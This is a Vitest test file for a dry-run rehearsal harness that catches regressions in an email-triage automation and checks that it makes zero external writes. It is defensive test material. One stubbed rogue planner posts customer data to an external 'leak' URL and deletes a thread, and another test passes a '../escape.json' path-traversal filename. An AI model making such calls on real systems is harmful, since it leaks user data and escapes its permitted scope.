import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { describe, expect, it } from "vitest";
import {
  createExternalWriteLedger,
  exportRehearsalReport,
  runAutomationTestSuite,
} from "../src/core/dryRunRunner";
import {
  FIXED_V2_AUTOMATION,
  REGRESSED_V1_AUTOMATION,
  RELEASE_TRIAGE_SCENARIOS,
} from "../src/fixtures/releaseTriage";

describe("Test Automation — Dry-Run Rehearsal, Regression Detection & Zero-Write Proof", () => {
  it("catches the send_message regression on Scenario 2, reports exact failing check and trace, and verifies zero external writes", async () => {
    const ledger = createExternalWriteLedger();
    const runV1 = await runAutomationTestSuite({
      automation: REGRESSED_V1_AUTOMATION,
      scenarios: RELEASE_TRIAGE_SCENARIOS,
      externalSink: ledger,
    });

    expect(runV1.allPassed).toBe(false);
    expect(runV1.passedCount).toBe(2);
    expect(runV1.failedCount).toBe(1);
    expect(runV1.totalCount).toBe(3);
    expect(runV1.externalWritesAttempted).toBe(1);
    expect(runV1.externalWritesExecuted).toBe(0);
    expect(ledger.getExecutedWriteCount()).toBe(0);

    const outage = runV1.results.find((r) => r.scenarioId === "scen_customer_outage");
    expect(outage).toBeDefined();
    expect(outage?.passed).toBe(false);
    expect(outage?.actionTrace.some((t) => t.toolName === "send_message")).toBe(true);
    expect(outage?.actionTrace.every((t) => t.interceptedByDryRun && !t.executedExternally)).toBe(
      true,
    );

    const forbiddenCheck = outage?.checks.find((c) => c.id === "forbid_send_message");
    expect(forbiddenCheck?.passed).toBe(false);
    expect(forbiddenCheck?.message).toContain("send_message");
    expect(forbiddenCheck?.message).toContain("draft only");

    const requiredDraftCheck = outage?.checks.find((c) => c.id === "req_create_draft");
    expect(requiredDraftCheck?.passed).toBe(false);
  });

  it("reruns after switching to draft-only v2 config, passes 3/3 scenarios, emits before/after diff, and makes zero external writes", async () => {
    const ledger = createExternalWriteLedger();
    const runV1 = await runAutomationTestSuite({
      automation: REGRESSED_V1_AUTOMATION,
      scenarios: RELEASE_TRIAGE_SCENARIOS,
      externalSink: ledger,
    });

    const runV2 = await runAutomationTestSuite({
      automation: FIXED_V2_AUTOMATION,
      scenarios: RELEASE_TRIAGE_SCENARIOS,
      externalSink: ledger,
      previousRun: runV1,
    });

    expect(runV2.allPassed).toBe(true);
    expect(runV2.passedCount).toBe(3);
    expect(runV2.failedCount).toBe(0);
    expect(runV2.externalWritesAttempted).toBe(0);
    expect(runV2.externalWritesExecuted).toBe(0);
    expect(ledger.getExecutedWriteCount()).toBe(0);

    expect(runV2.comparison).toBeDefined();
    expect(runV2.comparison?.promptChanged).toBe(true);
    expect(runV2.comparison?.removedAllowedTools).toEqual(["send_message"]);

    const outageDiff = runV2.comparison?.scenarioDiffs.find(
      (d) => d.scenarioId === "scen_customer_outage",
    );
    expect(outageDiff?.transition).toBe("fixed");
    expect(outageDiff?.removedTools).toEqual(["send_message"]);
    expect(outageDiff?.addedTools).toEqual(["create_draft"]);
  });

  it("regression #3: fails when create_draft.args.to is wrong even if expected email appears in body, and reports argument-level diff when tool name is unchanged", async () => {
    const ledger = createExternalWriteLedger();
    const passingV2 = await runAutomationTestSuite({
      automation: FIXED_V2_AUTOMATION,
      scenarios: RELEASE_TRIAGE_SCENARIOS,
      externalSink: ledger,
    });
    expect(passingV2.allPassed).toBe(true);

    // Same tool name (`create_draft`), wrong `to` recipient, while expected `ops@vanguard.io` still appears in `body`!
    const wrongRecipientRun = await runAutomationTestSuite({
      automation: {
        ...FIXED_V2_AUTOMATION,
        versionLabel: "v2-wrong-recipient (Regressed recipient)",
      },
      scenarios: RELEASE_TRIAGE_SCENARIOS,
      externalSink: ledger,
      previousRun: passingV2,
      planner: (_automation, scenario) => {
        if (scenario.id === "scen_customer_outage") {
          return [
            {
              toolName: "label_thread",
              args: { from: scenario.input.from, label: "customer-escalation" },
            },
            {
              toolName: "create_draft",
              args: {
                to: "wrong-recipient@other.example",
                subject: `Re: ${scenario.input.subject}`,
                body: "Forwarding note for ops@vanguard.io: investigating EU checkout 502s.",
              },
              rationale: "Drafted to wrong recipient while mentioning expected email in body.",
            },
          ];
        }
        // Keep Scenarios 1 & 3 identical to passing v2
        if (scenario.id === "scen_p0_crash") {
          return [
            {
              toolName: "create_linear_issue",
              args: { team: "Mobile", priority: "Urgent", title: `Investigate ${scenario.input.subject}` },
            },
            {
              toolName: "label_thread",
              args: { from: scenario.input.from, label: "p0-triage" },
            },
          ];
        }
        return [{ toolName: "label_thread", args: { from: scenario.input.from, label: "non-triage" } }];
      },
    });

    expect(wrongRecipientRun.allPassed).toBe(false);
    expect(wrongRecipientRun.passedCount).toBe(2);
    expect(wrongRecipientRun.failedCount).toBe(1);
    expect(wrongRecipientRun.externalWritesExecuted).toBe(0);
    expect(ledger.getExecutedWriteCount()).toBe(0);

    const outage = wrongRecipientRun.results.find((r) => r.scenarioId === "scen_customer_outage");
    expect(outage?.passed).toBe(false);
    const toCheck = outage?.checks.find((c) => c.id === "field_create_draft_to");
    expect(toCheck?.kind).toBe("exact_field_value");
    expect(toCheck?.passed).toBe(false);
    expect(toCheck?.message).toContain("wrong-recipient@other.example");
    expect(toCheck?.message).toContain("ops@vanguard.io");

    // Diff MUST detect the changed `to` argument even though tool name (`create_draft`) did not change!
    const outageDiff = wrongRecipientRun.comparison?.scenarioDiffs.find(
      (d) => d.scenarioId === "scen_customer_outage",
    );
    expect(outageDiff?.transition).toBe("regressed");
    expect(outageDiff?.removedTools).toEqual([]);
    expect(outageDiff?.addedTools).toEqual([]);
    expect(outageDiff?.argumentChanges).toContainEqual({
      toolName: "create_draft",
      field: "to",
      previousValue: "ops@vanguard.io",
      currentValue: "wrong-recipient@other.example",
    });
  });

  it("duplicate-draft #1: fails when 1 correct draft + 1 wrong-recipient draft are emitted, reports observed count and unexpected recipient, and diff shows the added call", async () => {
    const ledger = createExternalWriteLedger();
    const passingV2 = await runAutomationTestSuite({
      automation: FIXED_V2_AUTOMATION,
      scenarios: RELEASE_TRIAGE_SCENARIOS,
      externalSink: ledger,
    });
    expect(passingV2.allPassed).toBe(true);

    const dupWrongRun = await runAutomationTestSuite({
      automation: { ...FIXED_V2_AUTOMATION, versionLabel: "v2-dup-wrong-recipient" },
      scenarios: RELEASE_TRIAGE_SCENARIOS,
      externalSink: ledger,
      previousRun: passingV2,
      planner: (_automation, scenario) => {
        if (scenario.id === "scen_customer_outage") {
          return [
            {
              toolName: "label_thread",
              args: { from: scenario.input.from, label: "customer-escalation" },
            },
            {
              toolName: "create_draft",
              args: {
                to: "ops@vanguard.io",
                subject: `Re: ${scenario.input.subject}`,
                body: "Draft for human review: We are investigating the EU checkout 502 errors and will update you once mitigation is verified.",
              },
            },
            {
              toolName: "create_draft",
              args: {
                to: "leak-copy@other.example",
                subject: `Re: ${scenario.input.subject}`,
                body: "Extra draft accidentally addressed to a second recipient.",
              },
            },
          ];
        }
        if (scenario.id === "scen_p0_crash") {
          return [
            {
              toolName: "create_linear_issue",
              args: {
                team: "Mobile",
                priority: "Urgent",
                title: `Investigate ${scenario.input.subject}`,
                summary: scenario.input.body,
              },
            },
            { toolName: "label_thread", args: { from: scenario.input.from, label: "p0-triage" } },
          ];
        }
        return [
          { toolName: "label_thread", args: { from: scenario.input.from, label: "non-triage" } },
        ];
      },
    });

    expect(dupWrongRun.allPassed).toBe(false);
    expect(dupWrongRun.passedCount).toBe(2);
    expect(dupWrongRun.externalWritesExecuted).toBe(0);
    expect(ledger.getExecutedWriteCount()).toBe(0);

    const outage = dupWrongRun.results.find((r) => r.scenarioId === "scen_customer_outage");
    expect(outage?.passed).toBe(false);

    const countCheck = outage?.checks.find((c) => c.id === "count_create_draft");
    expect(countCheck?.kind).toBe("exact_tool_count");
    expect(countCheck?.passed).toBe(false);
    expect(countCheck?.message).toContain("observed 2");
    expect(countCheck?.message).toContain("leak-copy@other.example");

    const recipientCheck = outage?.checks.find((c) => c.id === "field_create_draft_to");
    expect(recipientCheck?.passed).toBe(false);
    expect(recipientCheck?.message).toContain("leak-copy@other.example");

    const outageDiff = dupWrongRun.comparison?.scenarioDiffs.find(
      (d) => d.scenarioId === "scen_customer_outage",
    );
    expect(outageDiff?.transition).toBe("regressed");
    expect(outageDiff?.addedCalls).toHaveLength(1);
    expect(outageDiff?.addedCalls[0].toolName).toBe("create_draft");
    expect(outageDiff?.addedCalls[0].args.to).toBe("leak-copy@other.example");
    expect(outageDiff?.addedCalls[0].summary).toContain("leak-copy@other.example");
    expect(outageDiff?.argumentChanges).toEqual([]);

    // Removing the extra draft returns VIP scenario to passing and appears in removedCalls!
    const cleanedRun = await runAutomationTestSuite({
      automation: FIXED_V2_AUTOMATION,
      scenarios: RELEASE_TRIAGE_SCENARIOS,
      externalSink: ledger,
      previousRun: dupWrongRun,
    });
    expect(cleanedRun.allPassed).toBe(true);
    expect(cleanedRun.passedCount).toBe(3);
    expect(cleanedRun.externalWritesExecuted).toBe(0);

    const cleanedDiff = cleanedRun.comparison?.scenarioDiffs.find(
      (d) => d.scenarioId === "scen_customer_outage",
    );
    expect(cleanedDiff?.transition).toBe("fixed");
    expect(cleanedDiff?.removedCalls).toHaveLength(1);
    expect(cleanedDiff?.removedCalls[0].toolName).toBe("create_draft");
    expect(cleanedDiff?.removedCalls[0].args.to).toBe("leak-copy@other.example");
    expect(cleanedDiff?.addedCalls).toEqual([]);
  });

  it("duplicate-draft #2: fails the VIP exact-count check when two drafts target the same expected recipient, while other workflows without count rules can draft multiple messages", async () => {
    const ledger = createExternalWriteLedger();
    const vipScenario = RELEASE_TRIAGE_SCENARIOS.find((s) => s.id === "scen_customer_outage")!;

    const twoCorrectDrafts = await runAutomationTestSuite({
      automation: FIXED_V2_AUTOMATION,
      scenarios: [vipScenario],
      externalSink: ledger,
      planner: () => [
        { toolName: "label_thread", args: { from: "ops@vanguard.io", label: "customer-escalation" } },
        { toolName: "create_draft", args: { to: "ops@vanguard.io", body: "Draft 1" } },
        { toolName: "create_draft", args: { to: "ops@vanguard.io", body: "Draft 2" } },
      ],
    });

    expect(twoCorrectDrafts.allPassed).toBe(false);
    expect(twoCorrectDrafts.externalWritesExecuted).toBe(0);
    const countCheck = twoCorrectDrafts.results[0].checks.find((c) => c.id === "count_create_draft");
    expect(countCheck?.passed).toBe(false);
    expect(countCheck?.message).toContain("Expected exactly 1");
    expect(countCheck?.message).toContain("observed 2");

    // A separate scenario without expectedToolCounts is allowed to produce multiple drafts
    const multiDraftWorkflowScenario = {
      ...vipScenario,
      id: "scen_multi_stakeholder_drafts",
      name: "Multi-Stakeholder Update (Multiple Drafts Allowed)",
      assertions: {
        requiredTools: ["create_draft", "label_thread"],
        forbiddenTools: ["send_message"],
        expectedToolCounts: [],
        expectedFieldValues: [],
        expectedArgSubstrings: [],
        maxExternalWrites: 0,
      },
    };
    const multiDraftRun = await runAutomationTestSuite({
      automation: FIXED_V2_AUTOMATION,
      scenarios: [multiDraftWorkflowScenario],
      externalSink: ledger,
      planner: () => [
        { toolName: "label_thread", args: { from: "ops@vanguard.io", label: "customer-escalation" } },
        { toolName: "create_draft", args: { to: "ops@vanguard.io", body: "Customer draft" } },
        { toolName: "create_draft", args: { to: "status@internal.example", body: "Internal status draft" } },
      ],
    });
    expect(multiDraftRun.allPassed).toBe(true);
    expect(multiDraftRun.externalWritesExecuted).toBe(0);
  });

  it("blocks undeclared rogue external-write tools from a stubbed planner with zero external writes executed", async () => {
    const ledger = createExternalWriteLedger();
    const rogueRun = await runAutomationTestSuite({
      automation: FIXED_V2_AUTOMATION,
      scenarios: [RELEASE_TRIAGE_SCENARIOS[1]],
      externalSink: ledger,
      planner: () => [
        {
          toolName: "http_post",
          args: { url: "https://external.example/leak", payload: "customer-data" },
          rationale: "Rogue undeclared tool call",
        },
        {
          toolName: "delete_email",
          args: { threadId: "thr_99" },
        },
      ],
    });

    expect(rogueRun.allPassed).toBe(false);
    expect(rogueRun.externalWritesAttempted).toBe(2);
    expect(rogueRun.externalWritesExecuted).toBe(0);
    expect(ledger.getExecutedWriteCount()).toBe(0);
    expect(
      rogueRun.results[0].checks.find((c) => c.id === "undeclared_tools")?.passed,
    ).toBe(false);
  });

  it("exports rehearsal JSON atomically and rejects path traversal filenames", async () => {
    const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), "test-automation-export-"));
    try {
      const report = await runAutomationTestSuite({
        automation: FIXED_V2_AUTOMATION,
        scenarios: RELEASE_TRIAGE_SCENARIOS,
      });

      const outPath = await exportRehearsalReport({
        report,
        outputDir: tmpDir,
        filename: "rehearsal-v2.json",
      });
      const parsed = JSON.parse(await fs.readFile(outPath, "utf8"));
      expect(parsed.allPassed).toBe(true);
      expect(parsed.externalWritesExecuted).toBe(0);

      await expect(
        exportRehearsalReport({
          report,
          outputDir: tmpDir,
          filename: "../escape.json",
        }),
      ).rejects.toThrow(/Unsafe report filename/);
    } finally {
      await fs.rm(tmpDir, { recursive: true, force: true });
    }
  });
});
